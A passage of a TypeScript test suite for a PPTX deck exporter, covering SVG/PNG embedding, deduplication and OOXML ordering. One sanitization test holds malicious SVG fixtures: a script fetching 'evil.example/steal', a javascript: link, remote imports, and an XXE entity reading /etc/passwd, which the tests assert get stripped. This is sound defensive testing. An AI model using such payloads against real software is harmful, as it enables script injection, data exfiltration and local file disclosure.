    makeSlotSlide('slot-normal', {}, 'rgba(127, 127, 127, 0.08)'),
    makeSlotSlide('slot-transparent-css', { transparent: '' }, 'rgba(0, 0, 0, 0)'),
    makeSlotSlide('slot-transparent-attr', { transparent: '' }, 'rgba(127, 127, 127, 0.08)'),
    makeSlotSlide('slot-computed-clear', {}, 'rgba(0, 0, 0, 0)'),
    makeSlotSlide('slot-transparent-false', { transparent: 'false' }, 'rgba(127, 127, 127, 0.08)'),
  ]);

  assert.deepEqual(Array.from(exported.slides[0].items, (i) => i.t), ['rect', 'pic'], 'normal contain slot keeps letterbox rect');
  assert.deepEqual(Array.from(exported.slides[1].items, (i) => i.t), ['pic'], 'transparent slot with clear .frame omits backdrop rect');
  assert.deepEqual(Array.from(exported.slides[2].items, (i) => i.t), ['pic'], 'transparent attribute alone suppresses backdrop rect');
  assert.deepEqual(Array.from(exported.slides[3].items, (i) => i.t), ['pic'], 'fully transparent computed .frame omits backdrop rect');
  assert.deepEqual(Array.from(exported.slides[4].items, (i) => i.t), ['rect', 'pic'], 'transparent="false" behaves like normal slot');
});

// ── 5. Dual-track OOXML asvg:svgBlip packaging, dedup, sanitization & order ──

test('Complex .svg file and data:image/svg+xml embed dual-track 3x PNG + sanitized SVG with OOXML asvg:svgBlip', async () => {
  const logoSvgPath = path.join(tmpRoot, 'complex-brand.svg');
  await writeFile(logoSvgPath, COMPLEX_GRADIENT_SVG, 'utf8');

  const base64DataSvg =
    'data:image/svg+xml;charset=utf-8;base64,' +
    Buffer.from(
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48"><circle cx="24" cy="24" r="20" fill="#D2232A"/></svg>',
      'utf8',
    ).toString('base64');

  const utf8DataSvg =
    'data:image/svg+xml;utf8,' +
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">' +
    '<defs><linearGradient id="g"><stop offset="0%" stop-color="#111"/><stop offset="100%" stop-color="#999"/></linearGradient></defs>' +
    '<rect width="32" height="32" fill="url(#g)"/></svg>';

  const logoPng = encodePng(6, 2, Buffer.alloc(6 * 2 * 4, 0xaa));
  const dataPng1 = encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0x55));
  const dataPng2 = encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0x33));

  const logoUrl = 'studio://project/p1/deck/assets/complex-brand.svg';
  const data: DeckExportData = {
    slides: [
      {
        slideId: 's1',
        label: 'Cover',
        bg: 'FFFFFF',
        items: [
          { t: 'pic', x: 80, y: 60, w: 240, h: 80, url: logoUrl, name: 'brand-logo' },
          { t: 'pic', x: 400, y: 60, w: 96, h: 96, url: base64DataSvg, name: 'badge-b64' },
          { t: 'pic', x: 560, y: 60, w: 96, h: 96, url: utf8DataSvg, name: 'badge-utf8' },
        ],
      },
    ],
    patches: [],
    notes: {},
    warnings: [],
  };

  const outPath = path.join(tmpRoot, 'dual-track.pptx');
  const res = await writeDeckPptxFile(data, new Map(), outPath, {
    resolveUrlToFile: (u) => (u === logoUrl ? logoSvgPath : null),
    transcodeImageToPngAsync: async (req) => {
      if (req.filePath === logoSvgPath) return logoPng;
      if (req.url === base64DataSvg) return dataPng1;
      if (req.url === utf8DataSvg) return dataPng2;
      return null;
    },
  });

  assert.equal(res.slides, 1);
  assert.equal(res.warnings.length, 0);

  const zip = await JSZip.loadAsync(await readFile(outPath));
  const contentTypes = await zip.file('[Content_Types].xml')!.async('string');
  const slide1Xml = await zip.file('ppt/slides/slide1.xml')!.async('string');
  const slide1RelsXml = await zip.file('ppt/slides/_rels/slide1.xml.rels')!.async('string');

  assertStrictXmlWellFormed(contentTypes, '[Content_Types].xml');
  assertStrictXmlWellFormed(slide1Xml, 'slide1.xml');
  assertStrictXmlWellFormed(slide1RelsXml, 'slide1.xml.rels');

  assert.match(contentTypes, /<Default Extension="png" ContentType="image\/png"\/>/);
  assert.match(contentTypes, /<Default Extension="svg" ContentType="image\/svg\+xml"\/>/);
  assert.doesNotMatch(contentTypes, /application\/octet-stream/);

  const mediaFiles = Object.keys(zip.files).filter((f) => f.startsWith('ppt/media/'));
  assert.equal(mediaFiles.filter((f) => f.endsWith('.png')).length, 3);
  assert.equal(mediaFiles.filter((f) => f.endsWith('.svg')).length, 3);

  const imageRels = parseRels(slide1RelsXml).filter((r) => r.type === IMAGE_REL_TYPE);
  assert.equal(imageRels.length, 6, '3 SVG pics x 2 relationships (PNG + SVG) = 6 image relationships');
  const relById = new Map(imageRels.map((r) => [r.id, r.target]));

  const blipMatches = [...slide1Xml.matchAll(/<a:blip r:embed="(rId\d+)">([\s\S]*?)<\/a:blip>/g)];
  assert.equal(blipMatches.length, 3);

  const expectedExtRe = new RegExp(
    `<a:extLst><a:ext uri="${SVG_BLIP_EXT_URI.replace(/[{}]/g, '\\$&')}"><asvg:svgBlip xmlns:asvg="${SVG_BLIP_NS.replace(/\//g, '\\/')}" r:embed="(rId\\d+)"\\/><\\/a:ext><\\/a:extLst>$`,
  );

  for (const bm of blipMatches) {
    const rIdPng = bm[1];
    const blipInner = bm[2];
    const pngTarget = relById.get(rIdPng);
    assert.ok(pngTarget && /^\.\.\/media\/image\d+\.png$/.test(pngTarget), `expected PNG target for ${rIdPng}, got ${pngTarget}`);

    const extMatch = expectedExtRe.exec(blipInner);
    assert.ok(extMatch, `expected exact trailing asvg:svgBlip extLst inside <a:blip>, got: ${blipInner}`);
    const rIdSvg = extMatch[1];
    assert.notEqual(rIdSvg, rIdPng);

    const svgTarget = relById.get(rIdSvg);
    assert.ok(svgTarget && /^\.\.\/media\/image\d+\.svg$/.test(svgTarget), `expected SVG target for ${rIdSvg}, got ${svgTarget}`);

    const mediaSvgPath = `ppt/media/${path.basename(svgTarget)}`;
    const embeddedSvg = await zip.file(mediaSvgPath)!.async('string');
    assertStrictXmlWellFormed(embeddedSvg, mediaSvgPath);
    assert.match(embeddedSvg, /^<svg xmlns="http:\/\/www\.w3\.org\/2000\/svg"/);
  }

  const firstSvgRid = expectedExtRe.exec(blipMatches[0][2])![1];
  const firstSvgXml = await zip.file(`ppt/media/${path.basename(relById.get(firstSvgRid)!)}`)!.async('string');
  assert.match(firstSvgXml, /<linearGradient id="brandGrad"/);
  assert.match(firstSvgXml, /<clipPath id="badgeClip"/);
  assert.match(firstSvgXml, /<filter id="softGlow"/);
  assert.match(firstSvgXml, /fill-rule="evenodd"/);
  assert.match(firstSvgXml, /fill="url\(#brandGrad\)"/);

  const firstPngMedia = `ppt/media/${path.basename(relById.get(blipMatches[0][1])!)}`;
  assert.deepEqual(await zip.file(firstPngMedia)!.async('nodebuffer'), logoPng);
});

test('Reusing the same SVG logo across 20 slides (and duplicate sources/nested groups) stores only 1 .svg and 1 .png', async () => {
  const logoA = path.join(tmpRoot, 'shared-logo-a.svg');
  const logoB = path.join(tmpRoot, 'shared-logo-b.svg');
  await writeFile(logoA, COMPLEX_GRADIENT_SVG, 'utf8');
  await writeFile(logoB, COMPLEX_GRADIENT_SVG, 'utf8');

  const logoPng = encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0x77));
  const urlA = 'studio://project/p1/deck/assets/shared-logo-a.svg';
  const urlB = 'studio://project/p1/deck/assets/shared-logo-b.svg';

  const slides: DeckExportData['slides'] = Array.from({ length: 20 }, (_, idx) => {
    if (idx === 0) {
      return {
        slideId: 's1',
        label: 'P01',
        bg: 'FFFFFF',
        items: [
          { t: 'pic', x: 30, y: 20, w: 48, h: 16, url: urlA, name: 'header-logo-left' },
          { t: 'pic', x: 1800, y: 20, w: 48, h: 16, url: urlA, name: 'header-logo-right' },
        ],
      };
    }
    if (idx === 19) {
      return {
        slideId: 's20',
        label: 'P20',
        bg: 'FFFFFF',
        items: [
          {
            t: 'group',
            x: 800,
            y: 440,
            w: 320,
            h: 108,
            items: [{ t: 'pic', x: 800, y: 440, w: 320, h: 108, url: urlB, name: 'closing-logo' }],
          },
        ],
      };
    }
    return {
      slideId: `s${idx + 1}`,
      label: `P${idx + 1}`,
      bg: 'FFFFFF',
      items: [{ t: 'pic', x: 30, y: 20, w: 60, h: 20, url: urlA, name: `logo-${idx + 1}` }],
    };
  });

  const outPath = path.join(tmpRoot, 'dedup-20-slides.pptx');
  await writeDeckPptxFile({ slides, patches: [], notes: {}, warnings: [] }, new Map(), outPath, {
    resolveUrlToFile: (u) => (u === urlA ? logoA : u === urlB ? logoB : null),
    transcodeImageToPngAsync: async () => logoPng,
  });

  const zip = await JSZip.loadAsync(await readFile(outPath));
  const mediaFiles = Object.keys(zip.files).filter((f) => f.startsWith('ppt/media/'));
  const pngFiles = mediaFiles.filter((f) => f.endsWith('.png'));
  const svgFiles = mediaFiles.filter((f) => f.endsWith('.svg'));

  assert.equal(pngFiles.length, 1, `expected 1 deduplicated PNG across 20 slides, got: ${pngFiles.join(', ')}`);
  assert.equal(svgFiles.length, 1, `expected 1 deduplicated SVG across 20 slides, got: ${svgFiles.join(', ')}`);

  const slide1Rels = parseRels(await zip.file('ppt/slides/_rels/slide1.xml.rels')!.async('string')).filter(
    (r) => r.type === IMAGE_REL_TYPE,
  );
  assert.equal(slide1Rels.length, 2);

  const slide20Rels = parseRels(await zip.file('ppt/slides/_rels/slide20.xml.rels')!.async('string')).filter(
    (r) => r.type === IMAGE_REL_TYPE,
  );
  assert.deepEqual(
    slide20Rels.map((r) => r.target).sort(),
    slide1Rels.map((r) => r.target).sort(),
  );
  const slide20Xml = await zip.file('ppt/slides/slide20.xml')!.async('string');
  assert.match(slide20Xml, /<p:grpSp>[\s\S]*<asvg:svgBlip\b[\s\S]*<\/p:grpSp>/);
});

test('Malicious SVGs are thoroughly sanitized before embedding and empty/XXE/unreadable SVGs fall back to 3x PNG safely', async () => {
  const maliciousSvg =
    '<?xml version="1.0"?>' +
    '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">' +
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64" onload="alert(1)" ev:event="load">' +
    '<script>fetch("https://evil.example/steal")</script>' +
    '<foreignObject width="64" height="64"><div><img src="https://evil.example/px"/></div></foreignObject>' +
    '<use href="https://evil.example/sprite.svg#x"/>' +
    '<a href="javascript:alert(2)"><rect width="10" height="10"/></a>' +
    '<style>@import url("https://evil.example/x.css"); .safe { fill: #1A56C2; background: url(https://evil.example/bg.png); }</style>' +
    '<circle cx="32" cy="32" r="24" class="safe" onclick="evil()" filter="url(https://evil.example/f.svg#x)" undeclared:foo="bar"/>' +
    '<text x="8" y="36">Hi&nbsp;World &amp; Team</text>' +
    '</svg>';

  const maliciousPath = path.join(tmpRoot, 'malicious.svg');
  await writeFile(maliciousPath, maliciousSvg, 'utf8');

  const pngBuf = encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0x88));
  const malUrl = 'studio://project/p1/deck/assets/malicious.svg';

  const assembled = assembleDeckForPptx(
    {
      slides: [
        {
          slideId: 's1',
          bg: 'FFFFFF',
          items: [{ t: 'pic', x: 100, y: 100, w: 120, h: 120, url: malUrl, name: 'malicious-icon' }],
        },
      ],
      patches: [],
      notes: {},
      warnings: [],
    },
    new Map(),
    {
      resolveUrlToFile: (u) => (u === malUrl ? maliciousPath : null),
      transcodeImageToPng: () => pngBuf,
    },
  );

  const pptxBuf = buildPptxBuffer(assembled.deck);
  const zip = await JSZip.loadAsync(pptxBuf);
  const svgEntries = zip.file(/^ppt\/media\/.*\.svg$/);
  assert.equal(svgEntries.length, 1);

  const embeddedSvg = await svgEntries[0].async('string');
  assertStrictXmlWellFormed(embeddedSvg, 'embedded malicious.svg');

  assert.doesNotMatch(embeddedSvg, /<script\b/i);
  assert.doesNotMatch(embeddedSvg, /<foreignObject\b/i);
  assert.doesNotMatch(embeddedSvg, /<use\b/i);
  assert.doesNotMatch(embeddedSvg, /\bonload\s*=/i);
  assert.doesNotMatch(embeddedSvg, /\bonclick\s*=/i);
  assert.doesNotMatch(embeddedSvg, /\bev:/i);
  assert.doesNotMatch(embeddedSvg, /javascript:/i);
  assert.doesNotMatch(embeddedSvg, /https?:\/\/evil\.example/i);
  assert.doesNotMatch(embeddedSvg, /<!DOCTYPE/i);
  assert.doesNotMatch(embeddedSvg, /undeclared:foo/i);
  assert.doesNotMatch(embeddedSvg, /&nbsp;/i);
  assert.match(embeddedSvg, /<circle\b[^>]*cx="32"[^>]*r="24"/);
  assert.match(embeddedSvg, /<text\b[^>]*>Hi\u00A0World &amp; Team<\/text>/);

  // Defense-in-depth: direct buildPptxBuffer caller passing raw unsanitized svgData STILL gets sanitized
  const directBuf = buildPptxBuffer({
    slides: [
      {
        bg: 'FFFFFF',
        items: [
          {
            t: 'pic',
            x: 10,
            y: 10,
            w: 100,
            h: 100,
            data: pngBuf,
            ext: 'png',
            svgData: Buffer.from(maliciousSvg, 'utf8'),
          },
        ],
      },
    ],
  });
  const directZip = await JSZip.loadAsync(directBuf);
  const directSvg = await directZip.file(/^ppt\/media\/.*\.svg$/)[0].async('string');
  assert.doesNotMatch(directSvg, /<script\b|<foreignObject\b|onload=|evil\.example/i);
  assert.match(directSvg, /<circle\b/);

  // Graceful fallback: script-only, empty <svg/>, XXE <!ENTITY>, oversized (>2MB), and corrupt SVGs
  const scriptOnlyDataUrl =
    'data:image/svg+xml;base64,' +
    Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').toString('base64');
  const emptySvgDataUrl = 'data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"/>';
  const xxeSvgPath = path.join(tmpRoot, 'xxe.svg');
  await writeFile(
    xxeSvgPath,
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>',
    'utf8',
  );
  const oversizedSvgPath = path.join(tmpRoot, 'oversized.svg');
  await writeFile(
    oversizedSvgPath,
    `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/><!-- ${'A'.repeat(2 * 1024 * 1024 + 64)} --></svg>`,
    'utf8',
  );
  const corruptSvgPath = path.join(tmpRoot, 'corrupt.svg');
  await writeFile(corruptSvgPath, Buffer.from([0x00, 0x01, 0xff, 0xfe, 0x89, 0x50]));

  const fallbackOut = path.join(tmpRoot, 'fallback-png-only.pptx');
  const fallbackRes = await writeDeckPptxFile(
    {
      slides: [
        {
          slideId: 's1',
          bg: 'FFFFFF',
          items: [
            { t: 'pic', x: 10, y: 10, w: 60, h: 60, url: scriptOnlyDataUrl, name: 'script-only' },
            { t: 'pic', x: 90, y: 10, w: 60, h: 60, url: emptySvgDataUrl, name: 'empty-svg' },
            { t: 'pic', x: 170, y: 10, w: 60, h: 60, url: 'studio://project/p1/deck/assets/xxe.svg', name: 'xxe-svg' },
            { t: 'pic', x: 250, y: 10, w: 60, h: 60, url: 'studio://project/p1/deck/assets/oversized.svg', name: 'huge-svg' },
            { t: 'pic', x: 330, y: 10, w: 60, h: 60, url: 'studio://project/p1/deck/assets/corrupt.svg', name: 'corrupt-svg' },
          ],
        },
      ],
      patches: [],
      notes: {},
      warnings: [],
    },
    new Map(),
    fallbackOut,
    {
      resolveUrlToFile: (u) => {
        if (u.endsWith('xxe.svg')) return xxeSvgPath;
        if (u.endsWith('oversized.svg')) return oversizedSvgPath;
        if (u.endsWith('corrupt.svg')) return corruptSvgPath;
        return null;
      },
      transcodeImageToPngAsync: async () => pngBuf,
    },
  );

  assert.equal(fallbackRes.slides, 1);
  assert.equal(fallbackRes.counts.pic, 5);
  assert.equal(fallbackRes.warnings.length, 0);

  const fallbackZip = await JSZip.loadAsync(await readFile(fallbackOut));
  assert.equal(fallbackZip.file(/^ppt\/media\/.*\.svg$/).length, 0, 'invalid/empty/XXE SVGs must not emit ppt/media/*.svg');
  assert.equal(fallbackZip.file(/^ppt\/media\/.*\.png$/).length, 1, 'fallback PNG must still be embedded');
  const fallbackCt = await fallbackZip.file('[Content_Types].xml')!.async('string');
  assert.doesNotMatch(fallbackCt, /Extension="svg"/);
  const fallbackSlide = await fallbackZip.file('ppt/slides/slide1.xml')!.async('string');
  assert.doesNotMatch(fallbackSlide, /asvg:svgBlip/);
  assert.equal(prepareSafeSvgBlipBuffer('<svg xmlns="http://www.w3.org/2000/svg"><defs><rect width="10" height="10"/></defs></svg>'), null);
});

test('Pure PNG/JPG deck omits Extension="svg" and asvg:svgBlip cleanly (backward compatible)', async () => {
  const pngPath = path.join(tmpRoot, 'photo.png');
  const jpgPath = path.join(tmpRoot, 'photo.jpg');
  await writeFile(pngPath, encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0xee)));
  await writeFile(jpgPath, Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01, 0xff, 0xd9]));

  const assembled = assembleDeckForPptx(
    {
      slides: [
        {
          slideId: 's1',
          bg: 'FFFFFF',
          items: [
            { t: 'pic', x: 40, y: 40, w: 300, h: 200, url: 'studio://project/p1/deck/assets/photo.png' },
            { t: 'pic', x: 380, y: 40, w: 300, h: 200, url: 'studio://project/p1/deck/assets/photo.jpg' },
          ],
        },
      ],
      patches: [],
      notes: {},
      warnings: [],
    },
    new Map(),
    {
      resolveUrlToFile: (u) => (u.endsWith('.png') ? pngPath : u.endsWith('.jpg') ? jpgPath : null),
    },
  );

  const buf = buildPptxBuffer(assembled.deck);
  const zip = await JSZip.loadAsync(buf);
  const contentTypes = await zip.file('[Content_Types].xml')!.async('string');
  const slide1Xml = await zip.file('ppt/slides/slide1.xml')!.async('string');

  assertStrictXmlWellFormed(contentTypes, '[Content_Types].xml');
  assertStrictXmlWellFormed(slide1Xml, 'slide1.xml');
  assert.match(contentTypes, /Extension="png" ContentType="image\/png"/);
  assert.match(contentTypes, /Extension="jpg" ContentType="image\/jpeg"/);
  assert.doesNotMatch(contentTypes, /Extension="svg"/);
  assert.doesNotMatch(contentTypes, /image\/svg\+xml/);
  assert.equal(zip.file(/^ppt\/media\/.*\.svg$/).length, 0);
  assert.doesNotMatch(slide1Xml, /asvg:svgBlip/);
  assert.doesNotMatch(slide1Xml, /<a:extLst>/);
});

test('Semi-transparent SVG places <a:alphaModFix> strictly before <a:extLst> at the end of <a:blip> with valid OOXML', async () => {
  const logoPath = path.join(tmpRoot, 'translucent-logo.svg');
  const xlinkSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 40">' +
    '<defs><linearGradient id="base"><stop offset="0%" stop-color="#1A56C2"/><stop offset="100%" stop-color="#3B82F6"/></linearGradient>' +
    '<linearGradient id="derived" xlink:href="#base"/></defs>' +
    '<rect x="2" y="2" width="36" height="36" rx="6" fill="url(#derived)"/>' +
    '</svg>';
  await writeFile(logoPath, xlinkSvg, 'utf8');

  const pngBuf = encodePng(4, 4, Buffer.alloc(4 * 4 * 4, 0xcc));
  const assembled = assembleDeckForPptx(
    {
      slides: [
        {
          slideId: 's1',
          bg: 'FFFFFF',
          items: [
            {
              t: 'pic',
              x: 120,
              y: 120,
              w: 180,
              h: 180,
              alpha: 0.6,
              crop: { l: 0.05, t: 0.1, r: 0.05, b: 0.1 },
              shadow: { dx: 0, dy: 4, blur: 10, c: '000000', a: 0.2 },
              url: 'studio://project/p1/deck/assets/translucent-logo.svg',
              name: 'watermark-logo',
            },
          ],
        },
      ],
      patches: [],
      notes: {},
      warnings: [],
    },
    new Map(),
    {
      resolveUrlToFile: () => logoPath,
      transcodeImageToPng: () => pngBuf,
    },
  );

  const buf = buildPptxBuffer(assembled.deck);
  const zip = await JSZip.loadAsync(buf);
  const slide1Xml = await zip.file('ppt/slides/slide1.xml')!.async('string');
  const slide1RelsXml = await zip.file('ppt/slides/_rels/slide1.xml.rels')!.async('string');
  assertStrictXmlWellFormed(slide1Xml, 'slide1.xml');
  assertStrictXmlWellFormed(slide1RelsXml, 'slide1.xml.rels');

  const blipMatch = /<a:blip r:embed="(rId\d+)">([\s\S]*?)<\/a:blip>/.exec(slide1Xml);
  assert.ok(blipMatch, 'expected <a:blip> in slide1.xml');
  const blipInner = blipMatch[2];
  const alphaIdx = blipInner.indexOf('<a:alphaModFix amt="60000"/>');
  const extLstIdx = blipInner.indexOf('<a:extLst>');
  assert.ok(alphaIdx >= 0, `expected <a:alphaModFix amt="60000"/> inside <a:blip>, got: ${blipInner}`);
  assert.ok(extLstIdx > alphaIdx, `<a:extLst> must come strictly after <a:alphaModFix>, got: ${blipInner}`);
  assert.ok(blipInner.endsWith('</a:extLst>'), `<a:extLst> must be the final child of <a:blip>, got: ${blipInner}`);

  assert.match(
    slide1Xml,
    /<p:blipFill><a:blip r:embed="rId2"><a:alphaModFix amt="60000"\/><a:extLst><a:ext uri="\{96DAC541-7B7A-43D3-8B79-37D633B846F1\}"><asvg:svgBlip xmlns:asvg="http:\/\/schemas\.microsoft\.com\/office\/drawing\/2016\/SVG\/main" r:embed="rId3"\/><\/a:ext><\/a:extLst><\/a:blip><a:srcRect l="5000" t="10000" r="5000" b="10000"\/><a:stretch><a:fillRect\/><\/a:stretch><\/p:blipFill>/,
  );

  const svgEntry = zip.file(/^ppt\/media\/.*\.svg$/)[0];
  assert.ok(svgEntry);
  const embeddedSvg = await svgEntry.async('string');
  assertStrictXmlWellFormed(embeddedSvg, 'translucent-logo.svg');
  assert.match(embeddedSvg, /xmlns:xlink="http:\/\/www\.w3\.org\/1999\/xlink"/);
  assert.match(embeddedSvg, /xlink:href="#base"/);
});
